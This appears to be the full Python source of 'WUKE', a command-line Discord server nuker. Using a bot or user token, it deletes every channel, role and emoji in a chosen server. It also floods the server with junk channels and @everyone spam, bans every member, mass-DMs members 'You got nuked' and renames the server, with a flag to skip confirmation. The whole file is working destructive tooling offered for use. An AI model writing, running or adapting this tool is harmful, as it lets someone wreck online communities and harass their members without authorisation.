#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
WUKE v1.2.0 - Discord Server Nuker (CLI)

AS IS, no warranty. The author is NOT responsible for any nuked server.
"""

import argparse
import asyncio
import base64
import json
import os
import platform
import random
import string
import sys
import time

try:
    import aiohttp
except ImportError:
    print("missing dependency. run: pip install aiohttp")
    sys.exit(1)

VERSION = "1.2.0"
API = "https://discord.com/api/v10"
UA = "WUKE/" + VERSION
REPO = "https://github.com/whitigerxgaming-design/WUKE"

if os.name == "nt":
    os.system("")

R = "\033[38;5;196m"
DR = "\033[38;5;88m"
G = "\033[38;5;46m"
Y = "\033[38;5;220m"
W = "\033[97m"
M = "\033[38;5;244m"
B = "\033[1m"
X = "\033[0m"

BANNER = r"""
██╗    ██╗██╗   ██╗██╗  ██╗███████╗
██║    ██║██║   ██║██║ ██╔╝██╔════╝
██║ █╗ ██║██║   ██║█████╔╝ █████╗
██║███╗██║██║   ██║██╔═██╗ ██╔══╝
╚███╔███╔╝╚██████╔╝██║  ██╗███████╗
 ╚══╝╚══╝  ╚═════╝ ╚═╝  ╚═╝╚══════╝
"""


# ----------------------------------------------------------------------------
# helpers
# ----------------------------------------------------------------------------

def clear():
    os.system("cls" if os.name == "nt" else "clear")


def c(t, col):
    return "{}{}{}".format(col, t, X)


def p(t=""):
    print(t, flush=True)


def hr(n=66):
    return c("-" * n, DR)


def ram_gb():
    try:
        if os.path.exists("/proc/meminfo"):
            with open("/proc/meminfo") as f:
                for line in f:
                    if line.startswith("MemTotal:"):
                        return round(int(line.split()[1]) / 1024 / 1024, 1)
        import subprocess
        out = subprocess.check_output(["sysctl", "-n", "hw.memsize"]).decode()
        return round(int(out.strip()) / 1024 / 1024 / 1024, 1)
    except Exception:
        return "?"


def header():
    clear()
    p(c(BANNER, R))
    p(c(" WUKE v{} - AS IS, no warranty. Author not responsible for any server.".format(VERSION), W))
    p(c(" " + REPO, M))
    p(c(" The author is NOT responsible for anything you nuke.", M))
    p()
    p(c(" This box: {} core(s), {} GB RAM, {} {}".format(
        os.cpu_count(), ram_gb(), platform.system(), platform.machine()), W))
    p()


def box(title, *lines):
    width = 64
    p(c("  +" + "-" * width + "+", R))
    p(c("  | ", R) + c(title.ljust(width - 1), W) + c("|", R))
    for ln in lines:
        p(c("  | ", R) + c(ln.ljust(width - 1), M) + c("|", R))
    p(c("  +" + "-" * width + "+", R))
    p()


def ask(label, default=None):
    suffix = c(" [{}]".format(default), M) if default is not None else ""
    try:
        v = input("  " + c("> ", R) + c(label, W) + suffix + c(" ", W))
    except EOFError:
        return ""
    v = v.strip()
    return v if v else ("" if default is None else str(default))


def ask_int(label, default, lo=0, hi=500):
    while True:
        v = ask(label, default)
        try:
            n = int(v)
        except ValueError:
            p(c("    not a number", R))
            continue
        if n < lo or n > hi:
            p(c("    must be between {} and {}".format(lo, hi), R))
            continue
        return n


def ok(msg):
    p("  " + c("[+]", G) + " " + msg)


def err(msg):
    p("  " + c("[!]", R) + " " + msg)


def note(msg):
    p("  " + c("[*]", Y) + " " + msg)


def confirm(word="NUKE"):
    p()
    v = input("  " + c("type {} to confirm > ".format(word), R)).strip()
    return v.upper() == word.upper()


def rand_name(n=8):
    return "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(n))


def sanitize_token(raw):
    t = raw.strip().strip('"').strip("'").replace("\n", "").replace("\r", "")
    for pre in ("Bot ", "bot ", "BOT ", "Bearer ", "bearer "):
        if t.startswith(pre):
            t = t[len(pre):]
    return t.strip()


def mask(tok):
    if len(tok) < 12:
        return tok[:2] + "***"
    return tok[:6] + "..." + tok[-4:]


# ----------------------------------------------------------------------------
# REST
# ----------------------------------------------------------------------------

class DiscordAPI:
    def __init__(self, token, prefix="Bot "):
        self.token = token
        self.prefix = prefix
        self.session = None

    async def open(self):
        self.session = aiohttp.ClientSession(
            headers={
                "Authorization": self.prefix + self.token,
                "User-Agent": UA,
                "Content-Type": "application/json",
            },
            timeout=aiohttp.ClientTimeout(total=30),
        )

    async def close(self):
        if self.session:
            await self.session.close()

    async def req(self, method, path, json_body=None, params=None, extra_headers=None, retries=6):
        url = API + path
        headers = dict(extra_headers or {})
        for attempt in range(retries):
            try:
                async with self.session.request(
                    method, url, json=json_body, params=params, headers=headers
                ) as r:
                    if r.status == 429:
                        try:
                            body = await r.json()
                            wait = float(body.get("retry_after", 1.0))
                        except Exception:
                            wait = 1.0
                        await asyncio.sleep(wait + 0.35)
                        continue
                    if r.status in (502, 503, 504):
                        await asyncio.sleep(1.0 + attempt)
                        continue
                    if r.status == 204:
                        return 204, None
                    txt = await r.text()
                    try:
                        data = json.loads(txt) if txt else None
                    except Exception:
                        data = txt
                    return r.status, data
            except (aiohttp.ClientError, asyncio.TimeoutError):
                await asyncio.sleep(1.0 + attempt)
        return 0, None

    async def me(self):
        st, data = await self.req("GET", "/users/@me")
        return data if st == 200 and isinstance(data, dict) else None

    async def guilds(self):
        st, data = await self.req("GET", "/users/@me/guilds")
        return data if st == 200 and isinstance(data, list) else []

    async def guild_counts(self, gid):
        st, data = await self.req("GET", "/guilds/" + gid, params={"with_counts": "true"})
        if st == 200 and isinstance(data, dict):
            return data.get("approximate_member_count") or 0
        return 0

    async def members(self, gid):
        out = []
        after = "0"
        while True:
            st, data = await self.req(
                "GET", "/guilds/{}/members".format(gid),
                params={"limit": 1000, "after": after},
            )
            if st != 200 or not isinstance(data, list) or not data:
                break
            out.extend(data)
            after = data[-1]["user"]["id"]
            if len(data) < 1000:
                break
        return out


# ----------------------------------------------------------------------------
# login
# ----------------------------------------------------------------------------

async def try_token(token):
    """Returns (api, me) or (None, None). Tries bot auth, then raw auth."""
    for prefix in ("Bot ", ""):
        api = DiscordAPI(token, prefix=prefix)
        await api.open()
        me = await api.me()
        if me is not None:
            return api, me
        await api.close()
    return None, None


async def login(prefill=None, source=None):
    header()
    box(
        "BOT TOKEN REQUIRED",
        "paste the token of the bot you want to use",
        "Developer Portal -> your app -> Bot -> Reset Token",
        "",
        "q = quit",
    )

    while True:
        if prefill:
            p("  using token from " + c(source or "argument", M) + c("  (" + mask(prefill) + ")", M))
            token = sanitize_token(prefill)
            prefill = None
        else:
            token = sanitize_token(ask("bot token"))

        if token.lower() in ("q", "quit", "exit"):
            return None, None
        if not token:
            err("empty")
            continue

        p("  " + c("validating...", M))
        api, me = await try_token(token)

        if api:
            kind = "bot" if api.prefix == "Bot " else "user"
            ok("logged in as {} ({}) [{} token]".format(me.get("username"), me.get("id"), kind))
            return api, me

        if source:
            err("the token in {} is rejected".format(source))
            source = None
        else:
            err("token rejected (401).")
        p(c("      - was it reset? then the old one is dead", M))
        p(c("      - copy the WHOLE string, no spaces, no 'Bot ' prefix", M))
        p(c("      - a bot token, not a client secret", M))
        p(c("      - or delete token.txt and paste it fresh", M))
        p()


# ----------------------------------------------------------------------------
# config
# ----------------------------------------------------------------------------

DEFAULT_CFG = {
    "wipe_channels": True,
    "create_channels": True,
    "channel_count": 40,
    "channel_name": "wuke",
    "ping_count": 15,
    "ping_text": "@everyone WUKE was here",
    "ban_members": True,
    "ban_days": 0,
    "delete_roles": True,
    "create_roles": False,
    "role_count": 20,
    "wipe_emojis": True,
    "dm_members": True,
    "dm_text": "**WUKE** was here. You got nuked.",
    "change_icon": False,
    "icon_src": "",
    "change_name": False,
    "name_text": "wuke",
    "reason": "WUKE",
}


class Nuke:
    def __init__(self, api, guild, cfg):
        self.api = api
        self.g = guild
        self.cfg = cfg
        self.gid = guild["id"]
        self.hdr = {"X-Audit-Log-Reason": cfg["reason"][:500]}
        self.stats = {}
        self.created = []
        self.t0 = time.time()

    def bump(self, key, n=1):
        self.stats[key] = self.stats.get(key, 0) + n

    async def step_channels_delete(self):
        st, chans = await self.api.req("GET", "/guilds/{}/channels".format(self.gid))
        if st != 200 or not isinstance(chans, list):
            err("could not fetch channels")
            return
        sem = asyncio.Semaphore(8)

        async def one(ch):
            async with sem:
                s, _ = await self.api.req("DELETE", "/channels/" + ch["id"], extra_headers=self.hdr)
                if s in (200, 204):
                    self.bump("channels deleted")
                else:
                    self.bump("channel errors")

        note("deleting {} channel(s)...".format(len(chans)))
        await asyncio.gather(*[one(ch) for ch in chans])
        ok("channels deleted: {}".format(self.stats.get("channels deleted", 0)))

    async def step_channels_create(self):
        n = self.cfg["channel_count"]
        if n <= 0:
            return
        sem = asyncio.Semaphore(5)
        base = self.cfg["channel_name"].lower().replace(" ", "-")[:80] or "wuke"

        async def one(i):
            async with sem:
                name = base if n == 1 else "{}-{:03d}".format(base, i)
                s, d = await self.api.req(
                    "POST", "/guilds/{}/channels".format(self.gid),
                    json_body={"name": name, "type": 0},
                    extra_headers=self.hdr,
                )
                if s in (200, 201) and isinstance(d, dict):
                    self.bump("channels created")
                    self.created.append(d["id"])
                else:
                    self.bump("channel errors")

        note("creating {} channel(s)...".format(n))
        await asyncio.gather(*[one(i + 1) for i in range(n)])
        ok("channels created: {}".format(self.stats.get("channels created", 0)))

    async def step_ping(self):
        chans = list(self.created)
        if not chans:
            st, data = await self.api.req("GET", "/guilds/{}/channels".format(self.gid))
            if st == 200 and isinstance(data, list):
                chans = [ch["id"] for ch in data]
        per = self.cfg["ping_count"]
        if not chans or per <= 0:
            return
        sem = asyncio.Semaphore(6)
        text = self.cfg["ping_text"]

        async def one(cid):
            async with sem:
                for _ in range(per):
                    s, _ = await self.api.req(
                        "POST", "/channels/{}/messages".format(cid),
                        json_body={"content": text},
                    )
                    if s in (200, 201):
                        self.bump("messages sent")
                    else:
                        self.bump("message errors")

        note("spamming {} ping(s) in {} channel(s)...".format(per, len(chans)))
        await asyncio.gather(*[one(cid) for cid in chans])
        ok("messages sent: {}".format(self.stats.get("messages sent", 0)))

    async def step_roles(self):
        if self.cfg["delete_roles"]:
            st, roles = await self.api.req("GET", "/guilds/{}/roles".format(self.gid))
            if st == 200 and isinstance(roles, list):
                sem = asyncio.Semaphore(4)

                async def kill(r):
                    if r["id"] == self.gid or r.get("managed"):
                        return
                    async with sem:
                        s, _ = await self.api.req(
                            "DELETE", "/guilds/{}/roles/{}".format(self.gid, r["id"]),
                            extra_headers=self.hdr,
                        )
                        if s in (200, 204):
                            self.bump("roles deleted")

                note("deleting roles...")
                await asyncio.gather(*[kill(r) for r in roles])
                ok("roles deleted: {}".format(self.stats.get("roles deleted", 0)))

        n = self.cfg["role_count"] if self.cfg["create_roles"] else 0
        if n <= 0:
            return
        sem = asyncio.Semaphore(4)

        async def make(_):
            async with sem:
                s, _ = await self.api.req(
                    "POST", "/guilds/{}/roles".format(self.gid),
                    json_body={
                        "name": rand_name(6).upper(),
                        "color": random.randint(0, 0xFFFFFF),
                        "mentionable": True,
                    },
                    extra_headers=self.hdr,
                )
                if s in (200, 201):
                    self.bump("roles created")

        note("creating {} role(s)...".format(n))
        await asyncio.gather(*[make(i) for i in range(n)])
        ok("roles created: {}".format(self.stats.get("roles created", 0)))

    async def step_emojis(self):
        st, emojis = await self.api.req("GET", "/guilds/{}/emojis".format(self.gid))
        if st != 200 or not isinstance(emojis, list) or not emojis:
            return
        sem = asyncio.Semaphore(4)

        async def kill(e):
            async with sem:
                s, _ = await self.api.req(
                    "DELETE", "/guilds/{}/emojis/{}".format(self.gid, e["id"]),
                    extra_headers=self.hdr,
                )
                if s in (200, 204):
                    self.bump("emojis deleted")

        note("deleting {} emoji/emojis...".format(len(emojis)))
        await asyncio.gather(*[kill(e) for e in emojis])
        ok("emojis deleted: {}".format(self.stats.get("emojis deleted", 0)))

    async def step_ban(self):
        mem = await self.api.members(self.gid)
        if not mem:
            err("no members fetched (enable SERVER MEMBERS INTENT on the bot)")
            return
        days = self.cfg["ban_days"]
        sem = asyncio.Semaphore(2)

        async def one(m):
            async with sem:
                s, _ = await self.api.req(
                    "PUT", "/guilds/{}/bans/{}".format(self.gid, m["user"]["id"]),
                    params={"delete_message_days": days},
                    extra_headers=self.hdr,
                )
                if s in (200, 204):
                    self.bump("members banned")
                else:
                    self.bump("ban errors")

        note("banning {} member(s) (slow on purpose)...".format(len(mem)))
        await asyncio.gather(*[one(m) for m in mem])
        ok("members banned: {}".format(self.stats.get("members banned", 0)))

    async def step_dm(self):
        mem = await self.api.members(self.gid)
        if not mem:
            err("no members fetched, skipping DMs")
            return
        text = self.cfg["dm_text"]
        sem = asyncio.Semaphore(2)

        async def one(m):
            uid = m["user"]["id"]
            if m["user"].get("bot"):
                return
            async with sem:
                s, ch = await self.api.req(
                    "POST", "/users/@me/channels", json_body={"recipient_id": uid}
                )
                if s not in (200, 201) or not isinstance(ch, dict):
                    self.bump("dm errors")
                    return
                s2, _ = await self.api.req(
                    "POST", "/channels/{}/messages".format(ch["id"]),
                    json_body={"content": text},
                )
                if s2 in (200, 201):
                    self.bump("dms sent")
                else:
                    self.bump("dm errors")

        note("DMing {} member(s)...".format(len(mem)))
        await asyncio.gather(*[one(m) for m in mem])
        ok("DMs sent: {}".format(self.stats.get("dms sent", 0)))

    def _icon_payload(self):
        src = self.cfg["icon_src"]
        if not src:
            return None
        raw = None
        mime = "image/png"
        if src.startswith("http://") or src.startswith("https://"):
            import urllib.request
            try:
                with urllib.request.urlopen(src, timeout=20) as r:
                    raw = r.read()
                ctype = r.headers.get("Content-Type", "")
                if ctype.startswith("image/"):
                    mime = ctype.split(";")[0]
            except Exception:
                return None
        else:
            path = os.path.expanduser(src)
            if not os.path.isfile(path):
                return None
            with open(path, "rb") as f:
                raw = f.read()
            ext = os.path.splitext(path)[1].lower()
            mime = {".jpg": "image/jpeg", ".jpeg": "image/jpeg",
                    ".gif": "image/gif", ".webp": "image/webp"}.get(ext, "image/png")
        if len(raw) > 9 * 1024 * 1024:
            err("icon too big (max 9 MB)")
            return None
        return "data:{};base64,{}".format(mime, base64.b64encode(raw).decode())

    async def step_meta(self):
        body = {}
        if self.cfg["change_name"] and self.cfg["name_text"]:
            body["name"] = self.cfg["name_text"][:100]
        if self.cfg["change_icon"]:
            icon = self._icon_payload()
            if icon:
                body["icon"] = icon
            else:
                err("icon could not be loaded")
        if not body:
            return
        st, _ = await self.api.req(
            "PATCH", "/guilds/" + self.gid, json_body=body, extra_headers=self.hdr
        )
        if st in (200, 201):
            ok("server identity changed")
        else:
            err("could not change server identity")

    async def run(self):
        p()
        p(hr())
        p(" " + c("NUKE", R) + c(" -> " + self.g["name"], W))
        p(hr())
        if self.cfg["wipe_channels"]:
            await self.step_channels_delete()
        if self.cfg["create_channels"]:
            await self.step_channels_create()
        if self.cfg["ping_count"] > 0:
            await self.step_ping()
        if self.cfg["delete_roles"] or self.cfg["create_roles"]:
            await self.step_roles()
        if self.cfg["wipe_emojis"]:
            await self.step_emojis()
        if self.cfg["ban_members"]:
            await self.step_ban()
        if self.cfg["dm_members"]:
            await self.step_dm()
        if self.cfg["change_icon"] or self.cfg["change_name"]:
            await self.step_meta()

        took = round(time.time() - self.t0, 1)
        p()
        p(hr())
        p(" " + c("DONE", G) + c(" in {}s".format(took), M))
        for k, v in self.stats.items():
            p("   {:<18} {}".format(k, v))
        p(hr())


# ----------------------------------------------------------------------------
# screens
# ----------------------------------------------------------------------------

def toggle_row(i, label, value, extra=""):
    state = c("ON ", G) if value else c("OFF", M)
    p("  {}) [{}] {}{}".format(i, state, label, ("  " + c(extra, M)) if extra else ""))


def config_screen(guild, cfg, members):
    while True:
        header()
        p(" " + c("TARGET", M) + "  " + c(guild["name"], W) + c("  ({})".format(guild["id"]), M))
        p(" " + c("members", M) + " " + c(str(members), Y))
        p()
        p(hr())
        p(" " + c("WHAT DO YOU WANT TO DO?", W))
        p(hr())
        toggle_row(1, "delete all channels", cfg["wipe_channels"])
        toggle_row(2, "create channels", cfg["create_channels"], "count: " + str(cfg["channel_count"]))
        toggle_row(3, "spam @everyone", cfg["ping_count"] > 0, "per channel: " + str(cfg["ping_count"]))
        toggle_row(4, "ban all members", cfg["ban_members"], "delete msgs: " + str(cfg["ban_days"]) + "d")
        toggle_row(5, "delete all roles", cfg["delete_roles"])
        toggle_row(6, "create roles", cfg["create_roles"], "count: " + str(cfg["role_count"]))
        toggle_row(7, "delete all emojis", cfg["wipe_emojis"])
        toggle_row(8, "DM every member", cfg["dm_members"])
        toggle_row(9, "change server icon", cfg["change_icon"], cfg["icon_src"] or "no source")
        toggle_row(10, "change server name", cfg["change_name"], cfg["name_text"] or "-")
        p()
        p("  " + c("e", R) + ") edit values      " + c("r", R) + ") reset      " +
          c("b", R) + ") back      " + c("s", R) + ") " + c("START", G))
        p()
        ch = ask("choice").lower()

        if ch == "s":
            return True
        if ch == "b":
            return False
        if ch == "r":
            cfg.clear()
            cfg.update(json.loads(json.dumps(DEFAULT_CFG)))
            continue
        if ch == "e":
            edit_screen(cfg)
            continue
        if ch.isdigit():
            k = int(ch)
            if k == 1:
                cfg["wipe_channels"] = not cfg["wipe_channels"]
            elif k == 2:
                cfg["create_channels"] = not cfg["create_channels"]
            elif k == 3:
                cfg["ping_count"] = 0 if cfg["ping_count"] > 0 else 15
            elif k == 4:
                cfg["ban_members"] = not cfg["ban_members"]
            elif k == 5:
                cfg["delete_roles"] = not cfg["delete_roles"]
            elif k == 6:
                cfg["create_roles"] = not cfg["create_roles"]
            elif k == 7:
                cfg["wipe_emojis"] = not cfg["wipe_emojis"]
            elif k == 8:
                cfg["dm_members"] = not cfg["dm_members"]
            elif k == 9:
                cfg["change_icon"] = not cfg["change_icon"]
            elif k == 10:
                cfg["change_name"] = not cfg["change_name"]


def edit_screen(cfg):
    header()
    p(" " + c("EDIT VALUES", W) + c("  (empty = keep)", M))
    p(hr())
    cfg["channel_count"] = ask_int("channels to create", cfg["channel_count"], 0, 500)
    cfg["channel_name"] = ask("channel name", cfg["channel_name"]) or "wuke"
    cfg["ping_count"] = ask_int("pings per channel", cfg["ping_count"], 0, 200)
    cfg["ping_text"] = ask("ping message", cfg["ping_text"]) or "@everyone WUKE was here"
    cfg["ban_days"] = ask_int("delete message days on ban", cfg["ban_days"], 0, 7)
    cfg["role_count"] = ask_int("roles to create", cfg["role_count"], 0, 200)
    cfg["dm_text"] = ask("DM message", cfg["dm_text"]) or "WUKE was here."
    cfg["icon_src"] = ask("icon URL or local path", cfg["icon_src"] or "")
    cfg["name_text"] = ask("new server name", cfg["name_text"] or "wuke")
    cfg["reason"] = ask("audit log reason", cfg["reason"]) or "WUKE"


def select_screen(guilds, counts):
    header()
    p(" " + c("BOT IS IN {} SERVER(S)".format(len(guilds)), W))
    p(hr())
    for i, g in enumerate(guilds, 1):
        p("  {}) {:<38} {}  {}".format(
            c(str(i), R), g["name"][:38], c(g["id"], M),
            c(str(counts.get(g["id"], "?")) + " members", Y)))
    p(hr())
    p("  " + c("a", R) + ") all      " + c("q", R) + ") quit")
    p()
    raw = ask("number(s), comma separated")
    if raw.lower() == "q":
        return []
    if raw.lower() == "a":
        return guilds
    picked = []
    for part in raw.replace(" ", "").split(","):
        if part.isdigit() and 1 <= int(part) <= len(guilds):
            picked.append(guilds[int(part) - 1])
    return picked


# ----------------------------------------------------------------------------
# main
# ----------------------------------------------------------------------------

async def app(args):
    header()

    prefill, source = None, None
    if args.token:
        prefill, source = args.token, "--token"
    elif os.environ.get("WUKE_TOKEN"):
        prefill, source = os.environ["WUKE_TOKEN"], "WUKE_TOKEN"
    elif os.path.isfile("token.txt"):
        with open("token.txt") as f:
            t = f.read().strip()
        if t:
            prefill, source = t, "token.txt"

    api, me = await login(prefill, source)
    if not api:
        return

    if source != "token.txt":
        p()
        if ask("save token to token.txt? (y/N)", "n").lower() == "y":
            with open("token.txt", "w") as f:
                f.write(api.token)
            ok("saved to token.txt")

    p()
    input("  " + c("enter to open the server list", M))

    try:
        while True:
            guilds = await api.guilds()
            if not guilds:
                err("bot is in no servers")
                return

            counts = {}
            sem = asyncio.Semaphore(6)

            async def grab(g):
                async with sem:
                    counts[g["id"]] = await api.guild_counts(g["id"])

            await asyncio.gather(*[grab(g) for g in guilds])

            picked = select_screen(guilds, counts)
            if not picked:
                return

            for guild in picked:
                cfg = json.loads(json.dumps(DEFAULT_CFG))
                if not await config_screen(guild, cfg, counts.get(guild["id"], 0)):
                    break
                p()
                if not args.yes and not confirm():
                    note("skipped")
                    continue
                await Nuke(api, guild, cfg).run()
                p()
                input("  " + c("enter to continue", M))
    except KeyboardInterrupt:
        p("\n" + c("  aborted", R))
    finally:
        await api.close()


def main():
    ap = argparse.ArgumentParser(description="WUKE - Discord Server Nuker")
    ap.add_argument("-t", "--token", help="bot token")
    ap.add_argument("-y", "--yes", action="store_true", help="skip the NUKE confirmation")
    ap.add_argument("-v", "--version", action="version", version="WUKE " + VERSION)
    args = ap.parse_args()
    try:
        asyncio.run(app(args))
    except KeyboardInterrupt:
        pass


if __name__ == "__main__":
    main()
